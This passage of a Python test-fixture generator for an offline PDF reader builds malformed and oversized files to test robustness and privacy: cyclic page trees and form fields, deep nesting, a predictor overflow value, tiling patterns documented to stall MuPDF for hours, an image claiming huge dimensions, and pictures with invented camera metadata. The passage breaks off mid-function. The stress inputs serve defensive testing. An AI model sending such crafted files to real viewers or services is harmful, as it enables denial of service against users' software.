    return pdf.build(catalog, doc_id=doc_id("page-tree-middle-parent-cycle"))


def malformed_page_tree_shared_kids() -> bytes:
    pdf = Pdf()
    catalog = pdf.reserve()
    pages_root = pdf.reserve()
    kids_array = pdf.reserve()
    font = pdf.add("<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>")
    c1 = pdf.add_stream("", text_ops([(72, 720, 24, "Page 1: shared kids array")]))
    c2 = pdf.add_stream("", text_ops([(72, 720, 24, "Page 2: shared kids array")]))
    p1 = pdf.add(
        f"<< /Type /Page /Parent {pages_root} 0 R /MediaBox [0 0 612 792] /CropBox [0 0 612 792] /Rotate 0"
        f" /Resources << /Font << /F1 {font} 0 R >> >> /Contents {c1} 0 R >>"
    )
    p2 = pdf.add(
        f"<< /Type /Page /Parent {pages_root} 0 R /MediaBox [0 0 612 792] /CropBox [0 0 612 792] /Rotate 0"
        f" /Resources << /Font << /F1 {font} 0 R >> >> /Contents {c2} 0 R >>"
    )
    nodes = []
    for _ in range(1000):
        n = pdf.add(
            f"<< /Type /Pages /Parent {pages_root} 0 R /Kids {kids_array} 0 R /Count 0 >>"
        )
        nodes.append(f"{n} 0 R")
    elements = nodes + [f"{p1} 0 R", f"{p2} 0 R"]
    pdf.set(kids_array, "[" + " ".join(elements) + "]")
    pdf.set(
        pages_root,
        f"<< /Type /Pages /Kids {kids_array} 0 R /Count 2 >>",
    )
    pdf.set(catalog, f"<< /Type /Catalog /Pages {pages_root} 0 R >>")
    return pdf.build(catalog, doc_id=doc_id("page-tree-shared-kids"))


def malformed_page_labels_cycle() -> bytes:
    doc = Document("page-labels-cycle")
    boxes = " /CropBox [0 0 612 792] /BleedBox [0 0 612 792] /TrimBox [0 0 612 792] /ArtBox [0 0 612 792] /Rotate 0"
    doc.add_pages([
        Page(lines=[(72, 720, 24, "Page 1: /PageLabels cycle")], extra=boxes),
        Page(lines=[(72, 720, 24, "Page 2: /PageLabels cycle")], extra=boxes),
    ])
    label_node = doc.pdf.reserve()
    doc.pdf.set(label_node, f"<< /Kids [{label_node} 0 R] >>")
    doc.catalog_extra = f" /PageLabels {label_node} 0 R"
    return doc.build()


def malformed_outline_cycle() -> bytes:
    doc = Document("outline-cycle")
    doc.add_pages([Page(lines=[(72, 720, 24, "Outline items point at each other")])])
    root, a, b = doc.pdf.reserve(), doc.pdf.reserve(), doc.pdf.reserve()
    dest = f"/Dest [{doc.page_nums[0]} 0 R /Fit]"
    doc.pdf.set(a, f"<< /Title (A) /Parent {root} 0 R /Next {b} 0 R {dest} >>")
    doc.pdf.set(b, f"<< /Title (B) /Parent {root} 0 R /Next {a} 0 R /Prev {a} 0 R {dest} >>")
    doc.pdf.set(root, f"<< /Type /Outlines /First {a} 0 R /Last {b} 0 R /Count 2 >>")
    doc.catalog_extra = f" /Outlines {root} 0 R"
    return doc.build()


def malformed_predictor_colors() -> bytes:
    doc = Document("predictor-colors")
    compressed = zlib.compress(b"\x00\x00\x00\x00")
    image = doc.pdf.add_stream(
        "/Type /XObject /Subtype /Image /Width 1 /Height 1 /ColorSpace /DeviceRGB /BitsPerComponent 8 "
        "/Filter /FlateDecode /DecodeParms << /Predictor 15 /Colors 536870913 /Columns 1 >>",
        compressed,
    )
    doc.add_pages([Page(
        lines=[(72, 720, 24, "Image with malformed /Colors in predictor")],
        extra_content=b"q 72 0 0 72 72 600 cm /Im1 Do Q\n",
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )])
    return doc.build()


def malformed_huge_page() -> bytes:
    doc = Document("huge-page-size")
    doc.add_pages([Page(size=(1_000_000_000, 1_000_000_000), lines=[(72, 720, 24, "MediaBox 1e9 x 1e9")])])
    return doc.build()


def malformed_deep_nesting() -> bytes:
    depth = 10_000
    doc = Document("deep-nesting")
    doc.add_pages([Page(lines=[(72, 720, 24, "10,000 nested arrays")], extra=" /Junk " + "[" * depth + "]" * depth)])
    return doc.build()


def malformed_no_pages() -> bytes:
    doc = Document("no-pages")
    return doc.build()


def malformed_metadata_non_ascii_dates() -> bytes:
    doc = single_page_doc("metadata-non-ascii-dates", [(72, 720, 24, "Dates with non-ASCII characters")])
    info = doc.pdf.add(
        f"<< /Title (Dates with non-ASCII characters) /CreationDate {utf16_hex('D:2024年1月1日')} /ModDate (D:20241\\351) >>"
    )
    return doc.build(info=info)


def tiling_pattern_page(name: str, label: str, bbox: str, step: str, cell: str, resources: str = "") -> bytes:
    """A Letter page filled with a colored tiling pattern repeated every `step` points (#550)."""
    doc = Document(name)
    pattern = doc.pdf.add_stream(
        f"/Type /Pattern /PatternType 1 /PaintType 1 /TilingType 1 /BBox [{bbox}]"
        f" /XStep {step} /YStep {step} /Resources << {resources}>>",
        (cell + "\n").encode("latin-1"),
    )
    doc.add_pages([Page(
        lines=[(72, 720, 24, label)],
        extra_content=b"q /Pattern cs /P1 scn 0 0 612 792 re f Q\n",
        resources=f"/Pattern << /P1 {pattern} 0 R >> ",
    )])
    return doc.build()


def malformed_tiling_pattern_large_tile() -> bytes:
    """A tile as large as the page, repeated every 0.1 point (#550).

    MuPDF paints the whole tile once per repeat: at scale 1, about 2 x 10^13 pixels, hours of
    work. MuPDF 1.28 doubles only steps below 1/16 pixel.
    """
    return tiling_pattern_page("tiling-pattern-large-tile", "Page-sized tile, step 0.1",
                               "0 0 612 792", "0.1", "0 0 1 rg 500 600 100 100 re f")


def malformed_tiling_pattern_blend() -> bytes:
    """A 1-point tile repeated every 0.001 point, with a blend mode in its resources (#550).

    A blend mode anywhere in the pattern's resources makes MuPDF run the pattern's content once
    per repeat instead of painting a tile: about 4.8 x 10^11 runs for a Letter page.
    """
    return tiling_pattern_page("tiling-pattern-blend", "Blend-mode pattern, step 0.001",
                               "0 0 1 1", "0.001", "0 0 1 rg 0 0 1 1 re f",
                               "/ExtGState << /G << /BM /Multiply >> >> ")


def malformed_form_kids_parent_cycle() -> bytes:
    """AcroForm where /Kids and /Parent form a cycle (B7-05, #687, ADR 0030)."""
    doc = Document("form-kids-parent-cycle")
    doc.reserve_pages(1)
    page = doc.page_nums[0]
    parent = doc.pdf.reserve()
    child = doc.pdf.reserve()
    doc.pdf.set(
        parent,
        f"<< /FT /Tx /T (CycleParent) /Kids [{child} 0 R] /Parent {child} 0 R >>",
    )
    doc.pdf.set(
        child,
        f"<< /Type /Annot /Subtype /Widget /Rect [72 650 240 674] /F 4 /P {page} 0 R"
        f" /Parent {parent} 0 R /Kids [{parent} 0 R] >>",
    )
    doc.set_page(0, Page(lines=[(72, 740, 14, "Cyclic form field hierarchy")], annots=[child]))
    acro = doc.pdf.add(f"<< /Fields [{parent} 0 R] /DA (/Helv 12 Tf 0 g) >>")
    doc.catalog_extra = f" /AcroForm {acro} 0 R"
    return doc.build()


def malformed_form_fields_not_array() -> bytes:
    """AcroForm whose /Fields entry is an integer instead of an array (B7-05, #687, ADR 0030)."""
    doc = Document("form-fields-not-array")
    doc.reserve_pages(1)
    page = doc.page_nums[0]
    widget = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Tx /T (Loose) /Rect [72 650 240 674] /F 4 /P {page} 0 R >>"
    )
    doc.set_page(0, Page(lines=[(72, 740, 14, "AcroForm /Fields is not an array")], annots=[widget]))
    acro = doc.pdf.add("<< /Fields 42 /DA (/Helv 12 Tf 0 g) >>")
    doc.catalog_extra = f" /AcroForm {acro} 0 R"
    return doc.build()


def malformed_structure_elements_without_parent() -> bytes:
    """A tagged page whose parent tree lists elements that have no /P (#963)."""
    doc = Document("structure-elements-without-parent")
    doc.reserve_pages(1)
    tree_root = doc.pdf.reserve()
    page = doc.page_nums[0]
    linked = doc.pdf.add(f"<< /Type /StructElem /S /P /P {tree_root} 0 R /Pg {page} 0 R /K 0 >>")
    orphans = [
        doc.pdf.add(f"<< /Type /StructElem /S /P /Pg {page} 0 R /K {mcid} >>") for mcid in (1, 2)
    ]
    parent_tree = doc.pdf.add(
        f"<< /Nums [0 [{linked} 0 R {orphans[0]} 0 R {orphans[1]} 0 R]] >>"
    )
    doc.pdf.set(
        tree_root,
        f"<< /Type /StructTreeRoot /K [{linked} 0 R] /ParentTree {parent_tree} 0 R"
        " /ParentTreeNextKey 1 >>",
    )
    lines = ["Linked paragraph", "First paragraph without a parent", "Second paragraph without a parent"]
    doc.set_page(0, Page(
        extra_content="".join(
            f"/P <</MCID {mcid}>> BDC\nBT /F1 14 Tf 72 {720 - 40 * mcid} Td {pdf_string(line)} Tj ET\nEMC\n"
            for mcid, line in enumerate(lines)
        ).encode("latin-1"),
        extra=" /StructParents 0",
    ))
    doc.catalog_extra = f" /StructTreeRoot {tree_root} 0 R /MarkInfo << /Marked true >>"
    return doc.build()


def malformed_form_orphan_widget() -> bytes:
    """Widget annotation on a page that is not listed in /AcroForm /Fields (B7-05, #687, ADR 0030)."""
    doc = Document("form-orphan-widget")
    doc.reserve_pages(1)
    page = doc.page_nums[0]
    orphan = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Tx /T (OrphanField) /Rect [72 650 240 674]"
        f" /F 4 /P {page} 0 R /DA (/Helv 12 Tf 0 g) >>"
    )
    doc.set_page(0, Page(lines=[(72, 740, 14, "Orphan widget outside /Fields")], annots=[orphan]))
    acro = doc.pdf.add("<< /Fields [] /DA (/Helv 12 Tf 0 g) >>")
    doc.catalog_extra = f" /AcroForm {acro} 0 R"
    return doc.build()


def malformed_form_dotted_and_duplicate_names() -> bytes:
    """AcroForm containing field names with '.' and duplicate names (B7-05, #687, ADR 0030)."""
    doc = Document("form-dotted-and-duplicate-names")
    doc.reserve_pages(1)
    page = doc.page_nums[0]
    w1 = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Tx /T (bad.dotted) /Rect [72 650 240 674]"
        f" /F 4 /P {page} 0 R /DA (/Helv 12 Tf 0 g) >>"
    )
    w2 = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Tx /T (DuplicateName) /Rect [72 610 240 634]"
        f" /F 4 /P {page} 0 R /DA (/Helv 12 Tf 0 g) >>"
    )
    w3 = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Tx /T (DuplicateName) /Rect [72 570 240 594]"
        f" /F 4 /P {page} 0 R /DA (/Helv 12 Tf 0 g) >>"
    )
    doc.set_page(0, Page(lines=[(72, 740, 14, "Dotted and duplicate field names")], annots=[w1, w2, w3]))
    acro = doc.pdf.add(f"<< /Fields [{w1} 0 R {w2} 0 R {w3} 0 R] /DA (/Helv 12 Tf 0 g) >>")
    doc.catalog_extra = f" /AcroForm {acro} 0 R"
    return doc.build()


# --------------------------------------------------------------------------- on demand


def large_1000_pages(path: Path) -> None:
    """~200 MB: 1000 pages, each with a 256 x 256 RGB image (uncompressed) and searchable text."""
    rng = random.Random(1000)
    doc = Document("large-1000-pages")
    doc.reserve_pages(1000)
    for i in range(1000):
        image = doc.pdf.add_stream(
            "/Type /XObject /Subtype /Image /Width 256 /Height 256 /ColorSpace /DeviceRGB /BitsPerComponent 8",
            rng.randbytes(256 * 256 * 3),
        )
        doc.set_page(i, Page(
            lines=[(72, 740, 20, f"Page {i + 1} of 1000"),
                   (72, 716, 12, f"Search target: needle-{i + 1:04d} and the common word privacy.")],
            extra_content=b"q 468 0 0 468 72 180 cm /Im1 Do Q\n",
            resources=f"/XObject << /Im1 {image} 0 R >> ",
        ))
    path.write_bytes(doc.build())


def large_2000_pages(path: Path) -> None:
    """~300 MB: 2000 pages, each with a 224 x 224 RGB image (uncompressed) and searchable text."""
    rng = random.Random(2000)
    doc = Document("large-2000-pages")
    doc.reserve_pages(2000)
    for i in range(2000):
        image = doc.pdf.add_stream(
            "/Type /XObject /Subtype /Image /Width 224 /Height 224 /ColorSpace /DeviceRGB /BitsPerComponent 8",
            rng.randbytes(224 * 224 * 3),
        )
        extra_word = ""
        if i + 1 == 500:
            extra_word = " checkpoint-quarter"
        elif i + 1 == 1000:
            extra_word = " checkpoint-half"
        elif i + 1 == 1500:
            extra_word = " checkpoint-threequarters"
        elif i + 1 == 2000:
            extra_word = " checkpoint-final"
        doc.set_page(i, Page(
            lines=[(72, 740, 20, f"Page {i + 1} of 2000"),
                   (72, 716, 12, f"Search target: needle-{i + 1:04d} and the common word privacy.{extra_word}")],
            extra_content=b"q 468 0 0 468 72 180 cm /Im1 Do Q\n",
            resources=f"/XObject << /Im1 {image} 0 R >> ",
        ))
    path.write_bytes(doc.build())


CJK_CORPUS_LINES = [
    "隱私優先的 PDF 閱讀器，完全離線且注重使用者資料安全。",
    "本文件用於測試大量文字的搜尋效能與記憶體快取命中率。",
    "架構設計包含主行程與低權限子行程之間的訊息通訊與沙盒隔離機制。",
    "全文搜尋支援中英文混合文字層，並能正確處理字元位置與高亮方塊。",
    "任何改變頁面或文字的編輯操作皆會使受影響的快取資料立即失效。",
    "所有文字索引僅保留於記憶體中，不寫入磁碟亦不記錄於崩潰復原日誌。",
    "渲染優先原則確保在背景執行搜尋時，使用者捲動與縮放操作維持流暢。",
    "當快取容量超出限制上限時，系統將自動停止快取並維持逐頁擷取機制。",
]

EN_CORPUS_LINES = [
    "Privacy-first offline PDF reader for desktop environments.",
    "This document is generated for benchmarking text search performance.",
    "The application isolates the PDF rendering engine inside a secure sandbox.",
    "Full-text search operates on folded character layers with quad coordinates.",
    "Document modifications immediately invalidate stale cache entries.",
    "All search indices remain strictly in-memory and are never persisted to disk.",
    "Background search queries yield immediately to user rendering operations.",
    "Memory budgets protect against resource exhaustion on very large documents.",
]


def large_text_1000_pages(path: Path) -> None:
    """~4 MB: 1000 pages, each with ~40 lines of mixed English and Chinese searchable text."""
    doc = Document("large-text-1000-pages")
    doc.reserve_pages(1000)

    all_cjk = set("".join(CJK_CORPUS_LINES) + "第頁隱私優先閱讀器大量文字測試： 0123456789")
    codes = sorted({ord(ch) for ch in all_cjk})
    bfchars = "\n".join(f"<{c:04X}> <{c:04X}>" for c in codes)
    to_unicode = (
        "/CIDInit /ProcSet findresource begin\n12 dict begin\nbegincmap\n"
        "/CIDSystemInfo << /Registry (Adobe) /Ordering (UCS) /Supplement 0 >> def\n"
        "/CMapName /Adobe-Identity-UCS def\n/CMapType 2 def\n"
        "1 begincodespacerange\n<0000> <FFFF>\nendcodespacerange\n"
        f"{len(codes)} beginbfchar\n{bfchars}\nendbfchar\n"
        "endcmap\nCMapName currentdict /CMap defineresource pop\nend\nend\n"
    ).encode("latin-1")
    cmap = doc.pdf.add_stream("", to_unicode)
    descriptor = doc.pdf.add(
        "<< /Type /FontDescriptor /FontName /MingLiU /Flags 6 /FontBBox [0 -200 1000 900]"
        " /ItalicAngle 0 /Ascent 880 /Descent -120 /CapHeight 880 /StemV 93 >>"
    )
    cid_font = doc.pdf.add(
        "<< /Type /Font /Subtype /CIDFontType0 /BaseFont /MingLiU"
        " /CIDSystemInfo << /Registry (Adobe) /Ordering (CNS1) /Supplement 0 >>"
        f" /FontDescriptor {descriptor} 0 R >>"
    )
    cjk_font = doc.pdf.add(
        "<< /Type /Font /Subtype /Type0 /BaseFont /MingLiU /Encoding /UniCNS-UCS2-H"
        f" /DescendantFonts [{cid_font} 0 R] /ToUnicode {cmap} 0 R >>"
    )

    for i in range(1000):
        lines: list[tuple[int, int, int, str]] = []
        cjk_ops: list[str] = []
        for line_idx in range(40):
            y = 720 - line_idx * 14
            if line_idx == 0:
                lines.append((72, y, 10, f"Page {i + 1} of 1000 - privacy target: needle-{i + 1:04d}"))
            elif line_idx == 1:
                zh = f"第 {i + 1} 頁：隱私優先的 PDF 閱讀器大量文字測試"
                zh_hex = zh.encode("utf-16-be").hex().upper()
                cjk_ops.append(f"BT /F2 10 Tf 72 {y} Td <{zh_hex}> Tj ET\n")
            elif line_idx % 2 == 0:
                en = EN_CORPUS_LINES[(line_idx // 2) % len(EN_CORPUS_LINES)]
                lines.append((72, y, 10, en))
            else:
                zh = CJK_CORPUS_LINES[((line_idx - 1) // 2) % len(CJK_CORPUS_LINES)]
                zh_hex = zh.encode("utf-16-be").hex().upper()
                cjk_ops.append(f"BT /F2 10 Tf 72 {y} Td <{zh_hex}> Tj ET\n")

        doc.set_page(i, Page(
            lines=lines,
            extra_content="".join(cjk_ops).encode("latin-1"),
            fonts=f"/F2 {cjk_font} 0 R ",
        ))
    path.write_bytes(doc.build())


def outline_100k(path: Path) -> None:
    """100,000 top-level outline items (exceeds the 10,000 item limit; must be truncated)."""
    entries = [(f"Item {n}", 0, 0) for n in range(100_000)]
    doc = Document("outline-100k-items")
    doc.reserve_pages(1)
    doc.set_page(0, Page(lines=[(72, 720, 24, "100,000 outline items")]))
    doc.catalog_extra = f" /Outlines {add_outline(doc, entries)} 0 R"
    path.write_bytes(doc.build())


def large_a0_poster(path: Path) -> None:
    """An A0 poster (2384 x 3370 pt): a 1600 x 1200 photo, a chart of 5000 line segments and 360
    lines of small text, to time drawing one very large page at high zoom (B3-09)."""
    rng = random.Random(2384)
    doc = Document("large-a0-poster")
    doc.reserve_pages(1)
    photo = doc.pdf.add_stream(
        "/Type /XObject /Subtype /Image /Width 1600 /Height 1200 /ColorSpace /DeviceRGB /BitsPerComponent 8",
        rng.randbytes(1600 * 1200 * 3),
    )
    chart = ["q 0.20 0.40 0.70 RG 1.5 w 144 1550 m"]
    for i in range(1, 5000):
        x = 144 + i * 2096 / 5000
        y = 1550 + 250 * (((i // 50) % 2) * 2 - 1) * (i % 50) / 50 + rng.uniform(-30, 30)
        chart.append(f"{x:.2f} {y:.2f} l")
    chart.append("S Q")
    lines = [(144, 3180, 72, "A0 poster: drawing one very large page")]
    for column in range(3):
        for row in range(120):
            n = column * 120 + row + 1
            lines.append((144 + column * 720, 1180 - row * 9, 8,
                          f"Line {n:03d}: offline reading of a large page; search target poster-{n:03d}."))
    doc.set_page(0, Page(
        size=A0,
        lines=lines,
        extra_content=b"q 2096 0 0 1150 144 1950 cm /Im1 Do Q\n" + "\n".join(chart).encode("latin-1") + b"\n",
        resources=f"/XObject << /Im1 {photo} 0 R >> ",
    ))
    path.write_bytes(doc.build())


# --------------------------------------------------------------------------- corpus


# --------------------------------------------------------------------------- images (B2-08)
# Pictures for custom stamps: what a phone or a camera writes besides the pixels (EXIF with a
# GPS position, the camera make and model, the date) must not reach a saved PDF.

PRIVATE_MAKE = "Canon"
PRIVATE_MODEL = "Canon EOS 5D Mark IV"
PRIVATE_TIME = "2023:07:04 12:34:56"
PRIVATE_AUTHOR_NAME = "Jane Q. Private-Author"


def tiff_ifd(entries: list[tuple[int, int, int, bytes]], start: int) -> tuple[bytes, bytes]:
    """An IFD at offset `start` of a big-endian TIFF structure, and the data its entries point to.

    An entry is (tag, type, count, value); a value of more than four bytes goes to the data.
    """
    data_start = start + 2 + 12 * len(entries) + 4
    ifd = struct.pack(">H", len(entries))
    data = b""
    for tag, kind, count, value in entries:
        if len(value) <= 4:
            field_bytes = value.ljust(4, b"\x00")
        else:
            field_bytes = struct.pack(">I", data_start + len(data))
            data += value + (b"\x00" if len(value) % 2 else b"")
        ifd += struct.pack(">HHI", tag, kind, count) + field_bytes
    return ifd + struct.pack(">I", 0), data


def rationals(*pairs: tuple[int, int]) -> bytes:
    return b"".join(struct.pack(">II", num, den) for num, den in pairs)


def tiff_with_private_data() -> bytes:
    """EXIF as a camera writes it: make, model and time, and a GPS position (25 deg 2 min 3 s N,
    121 deg 33 min 54 s E)."""
    make = PRIVATE_MAKE.encode() + b"\x00"
    model = PRIVATE_MODEL.encode() + b"\x00"
    taken = PRIVATE_TIME.encode() + b"\x00"

    def build(gps_offset: int) -> tuple[bytes, bytes, bytes, bytes]:
        entries = [
            (0x010F, 2, len(make), make),
            (0x0110, 2, len(model), model),
            (0x0132, 2, len(taken), taken),
            (0x8825, 4, 1, struct.pack(">I", gps_offset)),
        ]
        ifd0, data0 = tiff_ifd(entries, 8)
        gps_start = 8 + len(ifd0) + len(data0)
        gps, gps_data = tiff_ifd(
            [
                (1, 2, 2, b"N\x00"),
                (2, 5, 3, rationals((25, 1), (2, 1), (3, 1))),
                (3, 2, 2, b"E\x00"),
                (4, 5, 3, rationals((121, 1), (33, 1), (54, 1))),
            ],
            gps_start,
        )
        return ifd0, data0, gps, gps_data

    ifd0, data0, gps, gps_data = build(0)
    ifd0, data0, gps, gps_data = build(8 + len(ifd0) + len(data0))
    return b"MM\x00*" + struct.pack(">I", 8) + ifd0 + data0 + gps + gps_data


def exif_app1() -> bytes:
    body = b"Exif\x00\x00" + tiff_with_private_data()
    return b"\xff\xe1" + struct.pack(">H", len(body) + 2) + body


def jpeg_segment(marker: int, body: bytes) -> bytes:
    return bytes((0xFF, marker)) + struct.pack(">H", len(body) + 2) + body


def dc_only_jpeg(width: int, height: int, pixel) -> bytes:
    """A baseline JPEG (YCbCr, no subsampling) of flat 8 x 8 blocks: each block is the color
    `pixel(x, y)` gives at its center. Tables of its own keep it small: sixteen DC categories of
    four bits, and an AC table with only the end of block."""
    assert width % 8 == 0 and height % 8 == 0
    out = bytearray(b"\xff\xd8")
    out += jpeg_segment(0xDB, bytes([0]) + bytes([1] * 64))
    components = b"".join(bytes((number, 0x11, 0)) for number in (1, 2, 3))
    out += jpeg_segment(0xC0, struct.pack(">BHHB", 8, height, width, 3) + components)
    out += jpeg_segment(0xC4, bytes([0x00, 0, 0, 0, 12] + [0] * 12) + bytes(range(12)))
    out += jpeg_segment(0xC4, bytes([0x10, 1] + [0] * 15) + bytes([0]))
    out += jpeg_segment(0xDA, bytes([3, 1, 0x00, 2, 0x00, 3, 0x00, 0, 63, 0]))
    bits = ""
    previous = [0, 0, 0]
    for top in range(0, height, 8):
        for left in range(0, width, 8):
            red, green, blue = pixel(left + 4, top + 4)
            luma = 0.299 * red + 0.587 * green + 0.114 * blue
            blue_diff = 128 - 0.168736 * red - 0.331264 * green + 0.5 * blue
            red_diff = 128 + 0.5 * red - 0.418688 * green - 0.081312 * blue
            for index, value in enumerate((luma, blue_diff, red_diff)):
                level = 8 * (min(255, max(0, round(value))) - 128)
                diff = level - previous[index]
                previous[index] = level
                size = abs(diff).bit_length()
                bits += format(size, "04b")
                if size:
                    amplitude = diff if diff > 0 else diff + (1 << size) - 1
                    bits += format(amplitude, f"0{size}b")
                bits += "0"  # the end of the block
    bits += "1" * (-len(bits) % 8)
    for start in range(0, len(bits), 8):
        byte = int(bits[start:start + 8], 2)
        out += bytes((byte,)) + (b"\x00" if byte == 0xFF else b"")
    return bytes(out) + b"\xff\xd9"


def stamp_picture(x: int, y: int) -> tuple[int, int, int]:
    """A red and blue picture with a green stripe: easy to tell from a mix-up."""
    if 24 <= x < 40:
        return (40, 160, 70)
    return (200, 40, 40) if y < 16 else (40, 60, 200)


def stamp_jpeg_with_exif() -> bytes:
    jpeg = dc_only_jpeg(64, 32, stamp_picture)
    return jpeg[:2] + exif_app1() + jpeg[2:]


def zlib_stored(data: bytes) -> bytes:
    """A zlib stream of stored blocks: the same bytes on every platform."""
    out = bytearray(b"\x78\x01")
    for start in range(0, max(len(data), 1), 65535):
        block = data[start:start + 65535]
        last = start + 65535 >= len(data)
        out += struct.pack("<BHH", 1 if last else 0, len(block), len(block) ^ 0xFFFF) + block
    return bytes(out) + struct.pack(">I", zlib.adler32(data))


def png_chunk(kind: bytes, data: bytes) -> bytes:
    return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))


def stamp_png_with_metadata() -> bytes:
    """An RGBA picture (the corner is see-through) with the chunks a camera or an editor adds."""
    width, height = 64, 32
    rows = bytearray()
    for y in range(height):
        rows.append(0)
        for x in range(width):
            red, green, blue = stamp_picture(x, y)
            rows += bytes((red, green, blue, 0 if x < 8 and y < 8 else 255))
    return b"\x89PNG\r\n\x1a\n" + b"".join([
        png_chunk(b"IHDR", struct.pack(">IIBBBBB", width, height, 8, 6, 0, 0, 0)),
        png_chunk(b"tEXt", b"Author\x00" + PRIVATE_AUTHOR_NAME.encode()),
        png_chunk(b"tEXt", b"Software\x00" + PRIVATE_MODEL.encode()),
        png_chunk(b"eXIf", tiff_with_private_data()),
        png_chunk(b"pHYs", struct.pack(">IIB", 2835, 2835, 1)),
        png_chunk(b"IDAT", zlib_stored(bytes(rows))),
        png_chunk(b"IEND", b""),
    ])


def stamp_png_huge() -> bytes:
    """A PNG that says it is 60000 x 60000 pixels, and has hardly any data."""
    return b"\x89PNG\r\n\x1a\n" + b"".join([
        png_chunk(b"IHDR", struct.pack(">IIBBBBB", 60000, 60000, 8, 2, 0, 0, 0)),
        png_chunk(b"IDAT", zlib_stored(bytes(3 * 16))),
        png_chunk(b"IEND", b""),
    ])


def fast_scan_jpeg_with_exif(width: int, height: int, dpi: int) -> bytes:
    """A compact deterministic baseline JPEG at `dpi` (with JFIF density and camera EXIF)
    for scanner worker tests (#689). Uses a 1-bit DC=0 Huffman table so A4 300/600 dpi stays
    under 420 KB while decoding to the full pixel dimensions."""
    assert width % 8 == 0 and height % 8 == 0
    out = bytearray(b"\xff\xd8")
    # JFIF APP0 carrying exact DPI (units = 1 -> dots per inch)
    out += jpeg_segment(0xE0, b"JFIF\x00\x01\x01\x01" + struct.pack(">HH", dpi, dpi) + b"\x00\x00")
    # Camera EXIF metadata that the scan worker must strip
    out += exif_app1()
    # Quantization table 0 (all 1s)
    out += jpeg_segment(0xDB, bytes([0]) + bytes([1] * 64))
    # SOF0 baseline 8-bit 3-component 4:4:4
    components = b"".join(bytes((number, 0x11, 0)) for number in (1, 2, 3))
    out += jpeg_segment(0xC0, struct.pack(">BHHB", 8, height, width, 3) + components)
    # DC Huffman table 0: 1-bit code '0' -> size 0; 5-bit codes 10000..11011 -> sizes 1..12
    dc_counts = [1, 0, 0, 0, 12] + [0] * 11
    dc_syms = [0] + list(range(1, 13))
    out += jpeg_segment(0xC4, bytes([0x00] + dc_counts + dc_syms))
    # AC Huffman table 0: 1-bit code '0' -> EOB (0x00)
    out += jpeg_segment(0xC4, bytes([0x10, 1] + [0] * 15 + [0]))
    # SOS
    out += jpeg_segment(0xDA, bytes([3, 1, 0x00, 2, 0x00, 3, 0x00, 0, 63, 0]))
    # First block sets light off-white (Y=240 -> level = 8*(240-128) = 896, Cb=128 -> 0, Cr=128 -> 0).
    # Every following block has DC diff = 0 (bit '0') and AC = EOB (bit '0') for all 3 components = 6 zero bits!
    # 896 = 0b1110000000 (size 10 -> 5-bit code for index 10 = 10000 + 9 = 11001, followed by 1110000000).
    blocks = (width // 8) * (height // 8)
    first_block = "11001" + "1110000000" + "0" + "00" + "00"  # Y (size 10 + 10 bits + EOB), Cb (0+EOB), Cr (0+EOB)
    zero_bits = (blocks - 1) * 6
    # Emit first_block + zero_bits + 1-bit padding to byte boundary.
    # Since zero_bits are all 0s, assemble directly in bytes without huge strings.
    prefix_len = len(first_block)
    total_bits = prefix_len + zero_bits
    pad_bits = (-total_bits) % 8
    # Build prefix bytes plus any leading zeros into a small bit string, then bulk-append zero bytes.
    tail_in_first = (8 - (prefix_len % 8)) % 8
    use_from_zeros = min(zero_bits, tail_in_first)
    rem_zeros = zero_bits - use_from_zeros
    head_bits = first_block + ("0" * use_from_zeros)
    if rem_zeros == 0 and pad_bits:
        head_bits += "1" * pad_bits
    scan = bytearray()
    for i in range(0, len(head_bits), 8):
        b = int(head_bits[i:i + 8], 2)
        scan.append(b)
        if b == 0xFF:
            scan.append(0x00)
    full_zero_bytes = rem_zeros // 8
    leftover_zeros = rem_zeros % 8
    if full_zero_bytes:
        scan.extend(b"\x00" * full_zero_bytes)
    if leftover_zeros:
        last_byte = int(("0" * leftover_zeros) + ("1" * pad_bits), 2)
        scan.append(last_byte)
        if last_byte == 0xFF:
            scan.append(0x00)
    out += scan + b"\xff\xd9"
    return bytes(out)


def packbits_repeat_row(byte_val: int, count: int) -> bytes:
    """Encodes a row of `count` identical bytes with TIFF PackBits (pure Python, identical across OSes)."""
    out = bytearray()
    rem = count
    while rem >= 2:
        run = min(rem, 128)
        out.append((257 - run) & 0xFF)
        out.append(byte_val)
        rem -= run
    if rem == 1:
        out.append(0)
        out.append(byte_val)
    return bytes(out)


def scan_tiff_packbits(width: int, height: int, dpi: int, monochrome: bool = False) -> bytes:
    """A big-endian TIFF at `dpi` using deterministic pure-Python PackBits compression (tag 259 = 32773)
    with private metadata tags (Make, Model, Software, DateTime, Artist) that the scan worker must strip (#689)."""
    if monochrome:
        row_bytes = (width + 7) // 8
        strip_data = packbits_repeat_row(0xFF, row_bytes) * height
        bps_entry = (0x0102, 3, 1, struct.pack(">H", 1))
        photometric = 1  # BlackIsZero
        spp = 1
    else:
        row_bytes = width * 3
        strip_data = packbits_repeat_row(0xEC, row_bytes) * height
        bps_entry = (0x0102, 3, 3, struct.pack(">HHH", 8, 8, 8))
        photometric = 2  # RGB
        spp = 3

    make = PRIVATE_MAKE.encode() + b"\x00"
    model = PRIVATE_MODEL.encode() + b"\x00"
    software = b"ScanDriver 1.0\x00"
    taken = PRIVATE_TIME.encode() + b"\x00"
    artist = PRIVATE_AUTHOR_NAME.encode() + b"\x00"

    def build(strip_offset: int) -> tuple[bytes, bytes]:
        entries = [
            (0x0100, 4, 1, struct.pack(">I", width)),               # ImageWidth
            (0x0101, 4, 1, struct.pack(">I", height)),              # ImageLength
            bps_entry,                                              # BitsPerSample
            (0x0103, 3, 1, struct.pack(">H", 32773)),               # Compression = PackBits
            (0x0106, 3, 1, struct.pack(">H", photometric)),         # PhotometricInterpretation
            (0x010F, 2, len(make), make),                           # Make (private)
            (0x0110, 2, len(model), model),                         # Model (private)
            (0x0111, 4, 1, struct.pack(">I", strip_offset)),        # StripOffsets
            (0x0115, 3, 1, struct.pack(">H", spp)),                 # SamplesPerPixel
            (0x0116, 4, 1, struct.pack(">I", height)),              # RowsPerStrip
